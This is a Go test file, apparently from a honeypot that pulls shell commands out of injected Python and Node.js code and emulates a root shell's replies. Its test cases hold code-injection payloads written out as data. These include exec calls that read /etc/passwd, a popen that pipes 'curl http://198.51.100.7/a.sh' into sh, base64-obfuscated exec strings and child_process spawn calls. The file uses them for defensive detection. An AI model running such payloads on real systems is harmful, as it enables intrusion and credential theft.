package main

import (
	"encoding/base64"
	"reflect"
	"strings"
	"testing"
)

func TestCodeCommands(t *testing.T) {
	b64 := base64.StdEncoding.EncodeToString([]byte(`import os; os.system("uname -a")`))
	for _, c := range []struct {
		code string
		js   bool
		want []string
	}{
		{`import os` + "\n" + `os.system("id; whoami")`, false, []string{"id; whoami"}},
		{`@exec("raise Exception(__import__('subprocess').check_output(['cat', '/etc/passwd']))")` + "\ndef f(): pass", false, []string{"cat /etc/passwd"}},
		{`def f(cd=exec('raise Exception(__import__("subprocess").check_output("id", shell=True))')): pass`, false, []string{"id"}},
		{`x = __import__("os").popen('curl http://198.51.100.7/a.sh | sh').read()`, false, []string{"curl http://198.51.100.7/a.sh | sh"}},
		{`exec(base64.b64decode("` + b64 + `"))`, false, []string{"uname -a"}},
		{`exec(__import__('base64').b64decode('` + b64 + `').decode())`, false, []string{"uname -a"}},
		{"import subprocess\ncmd = 'wget -q x'\nsubprocess.Popen(cmd, shell=True)", false, []string{"wget -q x"}},
		{`subprocess.run(["sh", "-c", "id"])`, false, []string{"sh -c id"}},
		{`run("kein Befehl") + call("x")`, false, nil},
		{`process.mainModule.require('child_process').execSync('echo $((41*271))').toString()`, true, []string{"echo $((41*271))"}},
		{`require("child_process").spawnSync("sh", ["-c", "id"])`, true, []string{"sh -c id"}},
		{`require('child_process').exec(Buffer.from('aWQ=','base64').toString())`, true, []string{"id"}},
		{"def hello(name):\n    print(name)", false, nil},
	} {
		if got := codeCommands(c.code, c.js); !reflect.DeepEqual(got, c.want) {
			t.Errorf("%s:\n  %q, erwartet %q", c.code, got, c.want)
		}
	}
	if n := len(codeCommands(strings.Repeat(`os.system("id");`, 100), false)); n != codeMaxCmds {
		t.Errorf("Grenze der Befehle: %d", n)
	}
}

func TestSimShell(t *testing.T) {
	s := &Session{m: testManager()}
	for in, want := range map[string]string{
		"id":                              "uid=0(root) gid=0(root) groups=0(root)\n",
		"echo $((41*271))":                "11111\n",
		"echo $((41*271)) && whoami":      "11111\nroot\n",
		"expr 7 \\* 6":                    "42\n",
		"echo -n abc | md5sum":            "900150983cd24fb0d6963f7d28e17f72  -\n",
		`sh -c "echo $((3+4*(2-1)))"`:     "7\n",
		"echo aGFsbG8= | base64 -d":       "hallo",
		"echo '$((1+1))'":                 "$((1+1))\n",
		"echo $((9223372036854775807*2))": "-2\n",
		"echo $((1/0))":                   "$((1/0))\n",
	} {
		if got, _ := simShell(s, in); got != want {
			t.Errorf("%s: %q, erwartet %q", in, got, want)
		}
	}
	if out, known := simShell(s, `powershell -c "41*271"`); known || out != "" {
		t.Errorf("powershell auf Linux: %q %v", out, known)
	}
}

func FuzzCodeCommands(f *testing.F) {
	f.Add(`exec(base64.b64decode("aWQ="))`, true)
	f.Add("cmd='''a'''\nos.system(cmd)", false)
	f.Add(`subprocess.run(["a", 'b\x41\u00e4', f"{x}"`, false)
	s := &Session{m: testManager()}
	f.Fuzz(func(t *testing.T, code string, js bool) {
		cmds := codeCommands(code, js)
		if len(cmds) > codeMaxCmds {
			t.Fatalf("%d Befehle", len(cmds))
		}
		for _, c := range cmds {
			if len(c) > 40*codeMaxLit {
				t.Fatalf("Befehl zu lang: %d", len(c))
			}
		}
		if out, _ := simShell(s, code); len(out) > simOutMax {
			t.Fatalf("Ausgabe zu lang: %d", len(out))
		}
	})
}
